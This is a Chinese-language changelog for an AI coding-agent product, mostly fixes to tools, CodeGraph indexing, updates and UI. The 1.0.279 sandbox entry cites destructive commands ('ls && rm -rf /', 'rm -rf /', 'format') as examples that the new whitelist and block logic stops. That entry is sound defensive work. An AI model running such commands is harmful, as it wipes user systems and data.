- **修复：`read_file_lines` 只传 `end_line` 而漏传 `start_line` 时硬报"缺少必需参数"**。[executor.rs](crates/cncoder-tools/src/executor.rs) 的 `execute_read_file_lines` 此前把 `start_line` 视为必需，模型多次只传 `end_line`+`file_path` 便整体失败（本次会话 3 处）。现按"调和而非拒绝"原则：只给 `end_line` 时把 `start_line` 默认到 1（从头读到 `end_line`），仅 `start_line` 与 `end_line` 都缺才报错。新增回归测试 `test_read_file_lines_end_only_defaults_start_to_1`。
- **codegraph_explore `database disk image is malformed`（1 处）**：根因（主表并发写坏）与查询工具自愈重试已在 1.0.289 修复并纳入写锁，`codegraph_explore` 已走 `run_codegraph_query` 自愈入口；本会话发生在修复版本部署前，当前代码已覆盖，无需新增改动。
- **read_file 臆造路径 `src/Core/Controller.php`（1 处）**：属模型路径猜测，`read_file` 已具备"文件不存在时给出相似文件建议"的恢复能力，不属工具 bug。

## [CLI/GUI 1.0.290] - 2026-09-15

### 修复：自动更新安装失败（安装环节没反应）+ 更新功能跨平台化

针对用户反馈"检查/下载正常，但点安装没反应、看不到正常安装界面"做根治，并把更新功能从仅 Windows 扩展为跨平台：

- **修复：安装引导不再依赖 PowerShell/pwsh**。[update.rs](gui/src-tauri/src/update.rs) 原逻辑 `unins000 /S` 静默卸载 + `setup.exe /S /D=` 静默安装，后改由 `pwsh -File install_update.ps1` 拉起安装器——但最终用户机器未必装有 PowerShell 7（`pwsh` 不在 PATH），导致点击安装后脚本直接失败、界面毫无反应。现改为各平台原生方式，无第三方运行时依赖。
- **Windows：原生 `.cmd` 批处理拉起 NSIS GUI 安装向导**。等待主进程退出 → `taskkill` 兜底结束旧进程 → `start "" setup.exe` 以独立进程拉起**正常的 GUI 安装向导**（非静默），`CREATE_NO_WINDOW` 隐藏控制台，全程不弹任何 CLI 窗口，用户看到标准安装界面。
- **跨平台：`check_update` 按当前平台选择安装包**（Windows `setup.exe` / macOS `.dmg` / Linux `.AppImage`·`.deb`·`.rpm`），不再只认 Windows 包。
- **跨平台：安装引导脚本按平台生成**——macOS 用 `.sh` 挂载 dmg 并打开 Finder；Linux 用 `.sh` 运行 AppImage 或交由系统软件中心安装 deb/rpm。
- **跨平台：进程拉起按平台**——Windows `cmd /c`（隐藏窗口）、macOS/Linux `sh script.sh`（后台运行），`cfg` 门控保证三个平台均可编译。

## [CLI/GUI 1.0.289] - 2026-09-15

### 修复：CodeGraph 主表损坏根因 + 前端"任务一启动即误判完成"

针对 09:09 之后会话暴露的两处根因问题做彻底修复：

- **修复：CodeGraph 主表频繁损坏（`database disk image is malformed`）根因**。[background\_indexer.rs](crates/cncoder-codegraph/src/background_indexer.rs) 持独立长连接写库、绕过 [facade.rs](crates/cncoder-codegraph/src/facade.rs) 的进程级 `CODEGRAPH_WRITE_LOCK`，与自动同步线程/agent 工具形成**两个并发写者**打到同一个 `codegraph.db`，导致主表被并发写坏、查询时才暴露。现 `CODEGRAPH_WRITE_LOCK` 暴露为 `pub(crate)`，后台索引器写库（删旧→插节点/边→写文件记录）纳入同一把锁 → 进程内同一时刻只有一个写者；`open_self_healing` 自愈的删库+重建也持锁，避免删掉正被写入的活连接文件。
- **修复：所有 codegraph 查询工具缺失"运行期损坏自愈重试"**。[codegraph\_tools.rs](crates/cncoder-tools/src/codegraph_tools.rs) 新增统一入口 `run_codegraph_query`（开库→查询→命中 SQLite 损坏则自愈重建→重试一次），应用到 `explore / callers / callees / references / hierarchy / path / test_affected / rename_symbol` 等此前裸调的查询工具——此前仅 `search` 有重试，`codegraph_explore` 命中损坏便直接失败返回、模型被迫手动 `codegraph_init --force` 重建。
- **增强：`is_healthy()` 增加 `PRAGMA quick_check`**，[facade.rs](crates/cncoder-codegraph/src/facade.rs) 现可探测主表（nodes/edges）页损坏，不再只查 FTS5；新增回归测试 `test_is_healthy_catches_main_table_corruption_keeps_header`。全量 151 个 codegraph 测试通过。
- **修复：任务一启动即误判"任务完成"**。[ChatPanel.tsx](gui/src/components/ChatPanel.tsx) 新增 `isFinalAssistantMessage` 终局判定——只有当某助手消息是其所在轮**最终消息**（其后再无工具调用/助手消息）时才把 `<summary-start>` 渲染为"任务完成"。此前模型在任务**早期**用 `<summary-start>` 包装"计划/进展"（如"## 全面代码审查计划"）也会被误判为完成。

## [CLI/GUI 1.0.288] - 2026-09-14

### 修复：PHP 项目 lint 报"无法识别项目类型" + apply_patch 缺 `type` 容错推断

针对考试项目（csip-php）会话 19:38 后暴露的工具层问题做根治，避免类似失败复发：

- **修复：PHP 项目 lint 不再误报"无法识别项目类型"**。[executor.rs](crates/cncoder-tools/src/executor.rs) 的项目类型检测新增 `composer.json` → `php`；`lint` 对 PHP 项目改为等价语法检查：递归收集 `.php` 文件（排除 `vendor/`）逐文件执行 `php -l` 并汇总语法错误。此前模型明知是 PHP 项目仍会调用 lint 却收到"无法识别"这类提示不足的报错。
- **补充：`format_code` / `check_dependencies` 补齐 PHP 分支**。`format_code` 对 PHP 给出明确引导（`php-cs-fixer fix .`），`check_dependencies` 用 `composer outdated` / `composer audit`，统一"无法识别项目类型"提示也一并补充 `composer.json` 说明。
- **修复：apply_patch 漏传 operation `type` 的容错**。[patch.rs](crates/cncoder-tools/src/patch.rs) 新增 `infer_and_fill_operation_types`：解析前对无歧义字段组合（`old_content`+`new_content`→`replace`；含 `after`→`insert`）自动补齐 `type`；[registry.rs](crates/cncoder-tools/src/registry.rs) 相应把 apply_patch 的 `type` 放宽为可选。避免因漏 `type` 被 schema 拦截后模型盲目重试。
- 新增回归测试 `test_collect_php_files`、`test_apply_patch_infers_missing_type`，并更新 `test_detect_project_type_tool` 覆盖 PHP。

## [CLI/GUI 1.0.287] - 2026-09-14

### 增强：CodeGraph 检索召回补强 + 修复仓库符号地图截断计数

对集成进判定链路的 codegraph 代码知识图谱（22 个 codegraph\_* 工具）做了一次系统梳理，确认调用图边构建（`resolve_all` 覆盖 `index_all`/`sync`/`index_file` 三处路径）、每轮自动上下文注入、跨语言解析全部可用，并修复/补强两处检索缺陷：

- **修复：仓库符号地图截断计数错误**：[agent.rs](crates/cncoder-core/src/agent.rs) 中「另有 N 个符号」原来恒显示 ≤15（用 `symbols.len()`），现正确显示被省略的符号数 `top_level_total - MAX_SYMBOLS_PER_FILE`。
- **增强：camelCase 中段词 / 中文中间词检索恢复**：[queries.rs](crates/cncoder-codegraph/src/db/queries.rs) 中 FTS5 默认 unicode61 分词无法拆开 `getUserById` 与连续中文，导致搜 `byId`、`获取用户` 中间段漏召回；`name_segment_vocab` 拆分表建了却从未接入检索。现 `search_nodes` 在 FTS 命中不足时追加段匹配回退（全小写 name 包含每个查询段的子串匹配，`ESCAPE` + `like_escape` 防通配符注入），不动 schema、免重建索引，`codegraph_search` 工具与每轮自动 RAG 同时受益。
- 新增回归测试 `test_search_segment_fallback_camelcase_and_cjk`；全量 150 个 codegraph 测试通过。

## [CLI/GUI 1.0.286] - 2026-09-14

### 修复：工具失败要显示"具体原因"而非"失败结果"

排查 10:24 之后聊天记录中的 `apply_patch` 失败（10:30:04、10:43:31），当时仅显示 `部分操作失败: 成功 2, 失败 1` + `建议: 未知错误`，不含任何可修正信息，模型只能盲目重试。

- **根因（只报结果未报原因）**：[patch.rs](crates/cncoder-tools/src/patch.rs) 与 [hashline.rs](crates/cncoder-tools/src/hashline.rs) 处理多操作批量编辑时，只聚合"成功 X, 失败 Y"的计数，逐个丢弃了 `error` 细节。[patch.rs] [hashline.rs] 现改为逐个列出失败操作：`- [Replace] src/Services/ExamService.php: 未找到要替换的内容…`
- **全面排查其它工具**：改动范围内，仅 `apply_patch`/`hash_edit` 存在该"计数丢原因"写法（`multi_file_edit`、`codegraph_*`、`run_command` 等其它工具均直接携带具体错误信息），无需改动。
- **根因（失败退化成"未知错误"无路可走）**：[agent.rs](crates/cncoder-core/src/agent.rs) 中失败自动重读最新内容的恢复只覆盖 `edit_file`，`apply_patch` 等锚点型编辑工具则落入分类器显示"未知错误"。现新增 `is_anchor_reread_tool`，把所有锚点定位型工具（apply_patch / hash_edit / multi_edit / multi_file_edit / syntax_aware_edit / insert_at_line / replace_lines）统一纳入——失败时自动读取最新文件内容回灌模型；并新增 `ToolErrorClass::EditConflict` 分类，即便取不到文件也给出"请 read_file 读取最新内容"的明确建议。

### 修复：文件变更框未固定在聊天最下方

文件变动框在布局上一直吸附于输入框上方的底部，但**只有后端「接受/还原」动作才广播 `session-changes-updated`**，Agent 正常写文件并不触发，因此只写文件的对话里变动框拿不到数据、表现为不显示。

- [ChatPanel.tsx](gui/src/components/ChatPanel.tsx)：`TaskSummaryCard` 接收 `agent`，在每一轮 Agent 运行结束（`isRunning` 变 false）时主动重新拉取 `get_session_changes`，任务完成即刻展示最新文件列表。
- 新增错误分类回归测试 `test_error_classification_edit_conflict`（agent.rs），断言锚点不一致类报错归为可恢复的 `EditConflict`。

## [CLI/GUI 1.0.285] - 2026-09-14

### GUI 前端统一规整：固定色全面迁移到主题语义 token

此前多个组件绕过设计系统，直接使用写死的 Tailwind 颜色类（gray-* / green-600 / orange-600 / amber-500 / red-500 等），不随深色/浅色/高对比主题切换，造成界面割裂。

本次统一（保留刻意设计：FileTree 文件类型图标色、Toast 深底白字）：

- [DiffViewer](gui/src/components/DiffViewer.tsx)：灰字 → `text-text-tertiary`，hover 底 → `surface-hover`，标签底 → `surface-active`；「回滚」按钮 `orange-600` → `warning` 色系
- [Settings](gui/src/components/Settings.tsx)：5 处「保存」绿色按钮 `green-600` → `success` 色系
- [UpdateSettings](gui/src/components/UpdateSettings.tsx)：版本状态 `green-500`/`red-500` → `success`/`error`
- [ChatPanel](gui/src/components/ChatPanel.tsx)：中断提醒/待处理状态 `amber-500` → `warning`；语音录音与失败提示 `red-500` → `error`

### 工具调用失败根因修复（杜绝再犯）

排查 08:48 后聊天记录中的工具失败：5 例真实失败、其中 `codegraph_search` 的 `database disk image is malformed` 在同场会话**重复发生 2 次**（此前 v1.0.276 的 FTS 完整性自愈重建仍复发）。

- **根因（codegraph 反复损坏）**：CodeGraph 数据库开启 `mmap_size=256MB`，且会话期间后台全量索引/增量同步会并发写同一 SQLite 文件。WAL 模式下只读方本有一致快照，但**内存映射读取与并发写方提交/checkpoint 竞争**，会在查询期抖出 `malformed`；`open_self_healing` 即便重建，也会被并发写方在一侧重新写坏，故"自愈后仍复发"。[db/mod.rs](crates/cncoder-codegraph/src/db/mod.rs) 现禁用 mmap（`mmap_size=0`），彻底移除该损坏来源。
- **根因（read_file 被混用参数打死）**：模型同时传 1-based 与 0-based 两种行范围风格时，工具直接 `InvalidArguments` 硬报错，打断任务并诱发重试。[executor.rs](crates/cncoder-tools/src/executor.rs) 改为**优先调和而非拒绝**：给 end_line 用 `start_line..end_line`、否则有 offset 用 0-based、否则用 start_line、都无则整读；任何混用组合都能得到合法范围。新增回归测试 `test_read_file_reconciles_mixed_range_styles`。
- 其余（`edit_file` 未找到匹配、`replace_lines` 缺 file）为模型选词/漏参，工具已给恢复引导，无代码缺陷。

## [CLI/GUI 1.0.284] - 2026-09-13

### 修复：设置中「编辑提供商」功能对自定义 OpenAI 提供商失效

用户反馈：通过「自定义 OpenAI 兼容」方式添加的提供商，打开编辑框时：

- 提供商类型下拉框错误显示为内置提供商（如 DeepSeek/OpenAI），而非「自定义 OpenAI 兼容」；
- 手动切换下拉框到「自定义 OpenAI 兼容」后，提供商名称不可修改，且 API 端点 / API Key 被清空——这是「编辑」不是「新建」，不应清空原配置。

根因：自定义提供商经 `add_custom_provider` 存储的 `provider_type` 是 `"openai"`（区分自定义提供商靠「名称是否内置」），编辑时未做归一化；同时类型下拉框的 `onChange` 在切换类型时会覆盖清空 name/base_url/模型；名称输入框在编辑态被 `disabled` 禁用。

修复（前端 `gui/src/components/Settings.tsx` + 后端 `gui/src-tauri/src/lib.rs`）：

- **类型归一化**：编辑时若提供商名非内置（或历史类型为 `custom/custom_openai/lmstudio/openai`），下拉框统一显示为「自定义 OpenAI 兼容」(`custom`)，不再误显示内置类型。
- **编辑态切换类型不再清空**：编辑模式下切换类型仅改 `provider_type`，保留已填写的名称 / API 端点 / API Key / 模型列表。
- **名称可编辑**：移除编辑态的 `disabled`，允许改名；保存时传入 `originalName`，后端据此更新同名条目并迁移 API Key 与 `default_provider`，避免"编辑变新建"。
- **路由器兼容 `custom`**：`build_provider_config` 将 `custom/custom_openai/lmstudio` 一律按 OpenAI 兼容协议构建，确保编辑保存后提供商仍正常路由，不会失效。

## [CLI/GUI 1.0.283] - 2026-09-13

### 聊天交互窗口宽度规范（Layout）

- 启动默认宽度 450 → **520px**
- 拖拽最小宽度 400 → **460px**，并新增**最大宽度 760px**
- 纯交互（专注）模式下分隔条隐藏、面板全宽（`flex-1`），**不受 760px 最大宽度限制**

## [CLI/GUI 1.0.282] - 2026-09-13

### 系统提示词直接约束"无谓重读"（前端提示 + 事中守卫双管齐下）

在 1.0.281 只读重读打转守卫（事中检测兜底）之上，进一步从源头约束模型行为——直接写进系统提示词：

- **DEFAULT_SYSTEM_PROMPT「Token 节约」节首新增强制规则**（`cus/cncoder-core/src/context.rs`）：调用任何只读工具前先自查该信息是否已在上下文存在，若已有则直接使用、别无谓"再确认一遍"；仅当该文件刚被修改或需读取新范围/新关键词时才允许再次读取，否则属高成本无收益行为。
- 与 1.0.281 的"同一只读目标反复读取 ≥4 次且无改动即注入收敛提示"守卫配合，从"告诉模型"和"检测兜底"两端共同遏制反复重读同一目标导致的打转。

## [CLI/GUI 1.0.281] - 2026-09-13

### 提升长任务执行效率，遏制简单任务拖尾打转

针对一次"简单 SQL 修复"竟耗时约 25 分钟、烧掉 260 万 token、调用 42 次工具的问题做了根因定位与优化：

- **定位**：瓶颈并非工具执行（39 次工具累计仅约 5 秒），而是模型对该任务做了约 40 次 LLM 推理轮，反复"重读同一文件–重复推导同一结论"打转；同时该会话跨多个无关任务后上下文已涨到约 12 万 token 且从未压缩，每次推理慢且聚焦差。
- **上下文压缩阈值 150k → 100k**（`cus/cncoder-core/src/agent.rs`、`config.rs`）：长会话在新任务起步即触发带摘要的压缩，摊薄单次推理 token 与耗时，让模型从精简聚焦的上下文出发。
- **新增只读重读打转守卫**（`cus/cncoder-core/src/agent.rs` `step_decide`）：既有循环检测只认"连续完全相同的工具签名"，模型换参数/换工具即可绕过；现新增判定——近期窗口内同一只读目标被反复读取 ≥ 4 次且无任何文件改动时，注入收敛提示，要求模型直接修改或结案，减少无谓重读重推。
- **max_iterations 默认 50 → 200**，且最终取值由设置中的用户配置驱动（后端 `save_config` 读取、写回 `agent.max_iterations`，前端默认值同步为 200），避免复杂任务过早中止，同时尊重用户的个性化设置。

## [CLI/GUI 1.0.280] - 2026-09-13

### 修复常见工具调用失败，提升任务完成率

针对真实项目（csip-php）今日使用过程中暴露的几类高频工具失败做了根因定位与修复，避免任务中途因工具失败卡住：

**write_file / 原子写入（`cncoder-tools/src/lib.rs`）**

- 修复写入目标文件时因 Windows 只读属性或文件被其它进程占用而报「拒绝访问 (os error 5)」的失败。
- 加固 `atomic_write_file_sync`：写入前自动清除目标只读属性；`NamedTempFile.persist`（rename 覆盖）遭 PermissionDenied 时，自动降级为直接截断写入并带短时重试，优先保证内容写成功。
- 新增 Windows 只读覆盖回归测试。

**http_request（`cncoder-tools/src/executor.rs`）**

- 修复跟随重定向失败（如目标服务返回重定向循环超过 10 次）时只输出笼统「请求失败」、模型无法定位的问题。
- 请求失败原因细分：重定向失败 / 超时 / 连接失败 / 请求体失败，并给出可操作建议（如本地服务循环可传 `follow_redirects=false`）。

**edit_file / multi_edit（`cncoder-tools/src/executor.rs`）**

- 「缺少必需参数 old_str」改为给出下一步指引：需提供准确复制的旧片段；若要整体覆写文件请改用 `write_file`，引导模型自纠，避免盲试。

## [CLI/GUI 1.0.279] - 2026-09-13

### 命令权限不足时改为用户审批（拒绝/本次允许/始终允许），杜绝直接执行失败

本版建立"权限不足不再硬失败"的命令执行权限机制：当执行某一命令时权限不足，会向用户弹出审批对话框，由用户在「拒绝 / 本次允许 / 始终允许」三选一中选择；若选「始终允许」，该命令自动写入持久化白名单（跨会话、跨项目生效）。机制与设置页「安全与沙箱」的权限模式、命令白名单、沙箱严格模式紧密联动，真正把执行权限交给用户配置。

**执行器（`cncoder-tools/src/executor.rs`）**

- 白名单门不再硬失败：命令不在白名单时返回 `ToolError::RequiresApproval`，由上层汇入用户审批对话框；新增 `session_allowed_commands` 会话级放行集，用户选「本次允许」后本会话内放行。
- 复合命令（含 `&&`、`||`、`;`、`|`）拆分后逐条校验，防止 `ls && rm -rf /` 借首词绕过白名单。
- 危险命令（`rm -rf /`、`format` 等）仍**硬性拦截、绝不弹窗**，先于白名单门校验。

**Agent（`cncoder-core/src/agent.rs`）**

- `check_sandbox_guard` 拒绝结果分类为 `SandboxDenial::Hard`（破坏性/路径越界，直接反馈失败）与 `Ask`（权限不足可询问用户，汇入审批弹窗）。
- `ApprovedAll`（始终允许）→ 同步会话放行 + 写入持久化审批规则 + 持久化信任列表；`Approved`（本次允许）→ 仅会话放行。

**沙箱（`cncoder-sandbox/src/{error.rs,permission.rs,guard.rs}`）**

- 新增 `SandboxError::ApprovalRequired` 变体；`guard_operation` 将权限不足与破坏性命令区分返回。
- 新增 `is_destructive_command`、`list_persistent_rules`、`remove_persistent_rule`、`list_all_persistent_rules`、`remove_persistent_rule_all`；持久化规则存于 `~/.cncoder/approval_rules.json`。
- 新增回归测试：破坏性命令硬拒、严格模式未知命令可询问、持久化规则加载。

**服务端 / GUI（`cncoder-server/src/main.rs`、`gui/src-tauri/src/lib.rs`）**

- `SandboxGuard` 初始化与配置热重载时均 `load_persistent_rules(project_root)`，使「始终允许」规则重启后仍生效。
- 新增 Tauri 命令 `get_approval_rules` / `remove_approval_rule`。
- 设置页「安全与沙箱」新增「已信任命令列表」，展示并管理跨项目持久化信任命令。

## [CLI/GUI 1.0.277] - 2026-09-13

### 修复项目仪表盘数据全部错误/停滞

本版针对仪表盘失效（任务进度不更新、Token 今日=0 / 周月停滞、会话概览与工具统计不准）定位到两处根因并根治，同时修正任务列表选取逻辑。

**Token 统计"今日恒 0 / 周月停滞"根因修复**

- 根因：仪表盘 Token 权威来源是每日用量账本 `~/.cncoder/usage/YYYY-MM-DD.jsonl`，而 GUI 真正入口是 `agent.run()`（分步循环），推理完成在 `step_decide` 的两个分支（工具调用 / 最终回复）定案——此前这两处只发 `InferenceComplete` 事件、**从不写账本**，导致今日文件缺失（账本停在 09-12）。上一轮修复落在 `run_single`，GUI 根本不走该路径，等同无效。
- 修复：在 `crates/cncoder-core/src/agent.rs` `step_decide` 的两个推理定案分支各补 `record_usage` 无条件落账，token 记录与成本估算解耦（未知价格按 0）。 `agent.rs` `step_decide`

**任务进度"新任务不显示"根因修复**

- 根因：`get_dashboard_stats` 取任务列表用 `sessions.iter().rev().take(20)`，但 `session_store.list()` 已按 `updated_at` **降序**返回，`.rev()` 反成升序再 `take(20)` 取的是 **20 条最早会话**；会话数一超 20，新会话永远进不了列表。
- 修复：`gui/src-tauri/src/lib.rs` 改为 `sessions.iter().take(20)` 直接取最近 20 条会话。 `lib.rs` `get_dashboard_stats`

最近活动、会话概览、工具 Top5、效率指标本质是同一会话事件流派生，随会话列表修正与 Token 账本恢复而正常更新，非独立故障。

## [CLI/GUI 1.0.276] - 2026-09-12

### 修复 codegraph 使用失败 + MCP 慢服务器被误杀超时

本版针对排查会话日志发现的两次工具失败根因进行真正修复，显著提升工具成功率。

**codegraph_search 失败修复（22:17 那次 `database disk image is malformed`）**

- 根因：`is_healthy()` 旧实现用**单个 token 的 FTS MATCH 探测**，但 FTS5 损坏可能只存在于**局部 segment/term**——探测词未命中损坏段时被误判"健康"，`open_self_healing` 因而跳过删除重建；真正搜索（多词 OR）读到损坏段才报错失败。
- 修复：`is_healthy()` 改用 FTS5 自带 **`integrity-check` 命令逐页校验整段倒排索引**与内容表一致性，**任意一处损坏都会报错**，保证 `open_self_healing` 可靠触发一次性删除重建自愈。 `crates/cncoder-codegraph/src/facade.rs` `is_healthy`
- 新增回归测试 `test_open_self_healing_detects_localized_fts_corruption`（注入损坏→判定不健康→自愈重建→可搜索），共 **149 个** codegraph 测试通过。

**mcp\_\_Playwright\_\_browser_navigate 超时修复（17:17 那次 `等待 MCP 服务器响应超时`）**

- 根因：MCP 客户端读响应用了**硬编码 30s 超时**，与 executor 侧设计的总超时（默认 120s，专门为慢 MCP 服务器预留）冲突——该 30s 内层超时把"仍在正常处理但较慢"的服务器（如 Playwright 冷启动 + 加载慢页面）提前判死，且留下残留导航导致后续 `ERR_ABORTED`。
- 修复：内层读超时放宽到 **300s**，只作真死/挂起兜底；真正的总预算仍由 executor 的 `tool_timeouts["mcp_timeout_secs"]`/`["mcp"]`（默认 120s）在 select! 中截断并触发服务器重启，语义清晰、不再误杀慢服务器。 `crates/cncoder-tools/src/mcp.rs` call 读循环

## [CLI/GUI 1.0.275] - 2026-09-12

### UI 样式调整：用户说话框改为 2px 青色强调色外框

- 用户说话框由 3px 橙色外框调整为 **2px 宽度的青色强调色（accent）外框**（跟随主题 `--accent`，浅色/深色/暗色主题自适应），去除背景色。 `ChatPanel.tsx`

## [CLI/GUI 1.0.274] - 2026-09-12

### UI 样式调整：用户说话框改为 3px 橙色外框

- 移除用户说话框的橙色半透明背景色，改为仅保留**3px 宽度的橙色实线外框**，观感更轻量清晰。 `ChatPanel.tsx`

## [CLI/GUI 1.0.273] - 2026-09-12

### 集成 ARKTS 解析器 + 常用编程语言支持扩展

本版聚焦 CodeGraph 语言支持扩展，新增 5 门语言解析，加上原有 16 门，合计支持 21 门常见编程语言。

**1. 新增语言支持（tree-sitter 解析 + 符号提取）**

- **ArkTS（HarmonyOS，`.ets`/`.arkts`）**：ArkTS 是 TS 超集，复用 TypeScript 语法与提取器，类/方法/字段结构一致。
- **R（`.r`）**：特殊处理 `name <- function(...)` 结构，函数名从父节点 `binary_operator` 左侧 `identifier` 解析。
- **Scala（`.scala`/`.sc`）**：类 / object / trait / 枚举 / 类型别名。
- **Bash（`.sh`/`.bash`/`.zsh`/`.ksh`）**：函数定义 + 变量赋值。
- **Haskell（`.hs`/`.lhs`）**：函数 / bind / 类型签名、data 类型、类型类、import 导入解析。

主要改动：`types.rs` 语言枚举扩展、`mod.rs` detect_language/get_extractor 接线、`engine.rs` get_parser_language 语法桥接、新增 `bash_extractor.rs`/`haskell_extractor.rs`/`r_extractor.rs`/`scala_extractor.rs` 提取器、Cargo.toml 新增 R/Scala/Bash/Haskell grammar 依赖（与 tree-sitter 0.22 兼容）。

SQL / Objective-C / Perl / Zig 因 crates.io 语法 SDK 与核心 tree-sitter 0.22 版本冲突（原生库 links 唯一）暂缓接入。

**3. 全量回归**：cncoder-codegraph 148 个测试全部通过（含新增 ArkTS/R/Scala/Bash/Haskell 集成测试），cncoder-tools 依赖构建正常；顺带清理 `queries.rs` 未使用的 `HashSet` 导入告警。

## [CLI/GUI 1.0.272] - 2026-09-12

### 任务完成总结稳定格式化 + token 统计兜底根治

本版彻底修复「任务结束后的任务完成总结，有时正常格式化并带本轮 token 统计、有时只有未格式化的总结且缺 token 统计」的间歇性问题。

**1. 收官兜底从「仅 isLoading 时」改为「每次 running→done 迁移必然执行」** `ChatPanel.tsx`

- 原兜底 effect 用 `if (!session.isLoading) return` 作守卫，而正常 `done` 路径里上一 effect 已把 `isLoading` 置为 false，导致最终确定性收官在 `done` 路径成为 no-op——一旦 `done` 分支的注入被竞态吞掉（rAF 批量边界 / Tauri drain 模式 2 秒超时 / 事件分批拆分），总结就未格式化且无统计，且无任何挽救。
- 改为通过 `prevRunningRef` 检测「曾经运行 → 现在结束」的迁移，对真正结束的那一轮**无条件**调用 `finalizeFinishedTurn`，并收敛到本轮实际运行的会话（`runId`）。
- `finalizeFinishedTurn` 内建去重守卫：`done` 已正确处理时是纯 no-op，不会重复注入 `<summary-start>` / 任务完成卡片 / 📊 统计行；未处理时则补全，形成独立于 `done` 的第二道确定性保险。

**2. 修复 `finalizeFinishedTurn` 的类型错误** `chatTransformers.ts`

- 索引访问 `copy[lastAssistantIdx]` 重新展开为联合类型，`content` 属性不存在于 `ToolCallDisplayItem`，导致 `tsc` 报错（此前被 vite/esbuild 构建掩盖）。
- 改为使用已被收窄的 `last` 变体构造替换项，`tsc` 通过。

**3. 修复测试遗漏的导入** `chatTransformers.test.ts`

- `finalizeFinishedTurn` 测试用例已存在但漏了 import，导致 3 个用例 `ReferenceError`；补上后 124 个转换/摘要测试全部通过。

**4. 解除 `tsc` 构建阻塞** `tsconfig.json`

- TS 5.9.3 将 `baseUrl` 标记为弃用并报错 `TS5101`，阻塞 `npm run build` 的 `tsc` 步骤；移除冗余 `baseUrl`，`paths` 改为相对写法 `./src/*`，完整构建（`tsc && vite build`）恢复正常。

## [CLI/GUI 1.0.271] - 2026-09-12

### codegraph 集成细节补全（对照原版 E:\develop\codegraph）

本版聚焦上一版暴露的"功能看着有、细节不完整"问题，修复两处真实缺口：

**1. 增量索引占位真实实现** `background_indexer.rs`

- 原 `is_file_unchanged` 是占位，恒返回 `false`，导致后台索引每次全量重扫所有文件，增量(incremental)配置形同虚设。
- 现改为查询 `files` 表已存 `content_hash` 与当前文件哈希比对，未变更则跳过。
- 同时 `index_file` 在每次索引后持久化 `FileEntry`（含 content_hash / modified_at / node_count），使增量判断真正生效（此前从不写文件记录，跳过永远不成立）。
- 新增回归测试 `test_incremental_skip_after_index`：首索引后同哈希判定为未变更，修改后判定为需重索引。

**2. 结构化搜索解析编译/接口收尾**

- 上一版新增的 `SearchOptions.path_contains/name_contains` 出现在多个显式初始化点（completion.rs、agent.rs），未加 `..Default::default()` 导致编译失败；已补齐，保证接口变更对全工作区可用。

## [CLI/GUI 1.0.270] - 2026-09-12

### 修复：codegraph_explore 自然语言探索常返回空

**根因**：`codegraph_explore` 的 query 常是一整句自然语言（如「正式考试 与 模拟考试 的区别 examinfo exam_status exam_source」）。FTS5 查询构造 `build_fts_query` 把每个关键词用空格连接，而 FTS5 空格术语之间是**隐式 AND** 语义，要求同一节点同时命中 ALL 关键词才返回，这对多关键词整句几乎永不满足，故 explore 常返回「没有有效内容」。

**修复**：`build_fts_query` 改用 **OR** 语义（任一词命中即可入候选），再由 bm25 排序 + `min_score` 过滤保证相关度，大幅提升召回率。[queries.rs](crates/cncoder-codegraph/src/db/queries.rs)

**严格测试**：

- 单元：插入含 `exam_source` 字段与中文 docstring 的节点后，单关键词可命中、完整自然语言 query 现可召回两个 exam 节点。[queries.rs](crates/cncoder-codegraph/src/db/queries.rs)
- 端到端：索引 PHP 的 ExamController（含中文 docstring），`build_context_formatted` 用与事故一致的 query 现返回非空 `## Code Context`。[facade.rs](crates/cncoder-codegraph/src/facade.rs)
- 全量：cncoder-codegraph 132 项、cncoder-tools 808 项测试全部通过，无回归。

## [CLI/GUI 1.0.269] - 2026-09-12

### 调整：聊天界面用户消息视觉

- **用户说话框改为橙色**：用户消息气泡背景与边框由主题色改为橙色（`bg-orange-500/15` + `border-orange-500/40`），在明暗主题下均可清晰辨识。[ChatPanel.tsx](gui/src/components/ChatPanel.tsx)
- **轮次间距 70px**：每轮对话中，用户说话框与上一轮会话之间留出 70px 垂直距离（`mt-[70px]`，首条消息除外），消息轮次分隔更清晰。[ChatPanel.tsx](gui/src/components/ChatPanel.tsx)

## [CLI/GUI 1.0.268] - 2026-09-12

### 新增：Tavily 国内镜像（api.tavily.cn）开箱即用

针对国内用户 api.tavily.com 经常超时/失败的问题，让 Tavily MCP 自动走国内镜像：

- **后端**：`install_mcp_skill` 安装识别为 Tavily 的服务器（名称或参数含 `tavily`/`tavily-mcp`/`@tavily/mcp`）且用户未显式设置 `TAVILY_BASE_URL` 时，自动注入 `TAVILY_BASE_URL=https://api.tavily.cn`。用户如需官方域名可自行覆盖。[lib.rs](gui/src-tauri/src/lib.rs)
- **前端**：MCP 设置页"常见 MCP 服务器安装示例"为 Tavily Search 增加**一键填充**按钮，自动填好名称/命令/参数，只需填写 API Key 即可安装。[Settings.tsx](gui/src/components/Settings.tsx)

### 改进：GitHub 内置 MCP 未配置 token 时的明确引导

- `list_repos` 未指定 owner 且未配置 token 时，拦截文案补充 `.env` 配置路径（项目根目录 `.env` 或用户全局 `~/.cncoder/.env`），并明确"需要认证的 GitHub 工具暂不可用"。[builtin\_mcp.rs](crates/cncoder-tools/src/builtin_mcp.rs)
- `github_api_error_for_test` 的 401/403 引导同步补充 `.env` 配置说明。

### 验证：内置服务器 + 外部 MCP 全量可用性测试

- **内置服务器**：新增集成测试 `test_builtin_memory_crud_works`（memory 增删查全链路）、`test_builtin_sqlite_query_works`（只读 query/list_tables/describe_table）、`test_builtin_github_list_repos_preempts_when_no_token`（无 token 拦截含 .env 指引）。cncoder-tools 集成测试 25 项全部通过。[bugfix\_test.rs](crates/cncoder-tools/tests/bugfix_test.rs)
- **外部 MCP（真实连接验证）**：临时验证程序读取用户 mcp_servers.json 逐个启动 client 并 list_tools —— **Playwright 连接成功（24 个工具）**、**Tavily Search 连接成功（5 个工具）**；并实际调用 `tavily_search` 走国内镜像**返回真实搜索结果（北京天气，4500+ 字符）**，确证 api.tavily.cn 可用。

### 验证

- `cargo check --workspace` 通过。
- cncoder-tools 集成测试 25 项全部通过。
- 前端 `npm run build`（含类型检查）通过。

## [CLI/GUI 1.0.267] - 2026-09-12

### 修复：最新会话剩余工具失败根因（Tavily 幽灵工具 / GitHub 401）

对 `session_20260912020802` 的 188 次工具事件逐帧复盘，确认 1.0.266 已修复 web_fetch 403 / check_code_health / begin_edit_transaction 后，剩余失败根因并修复：

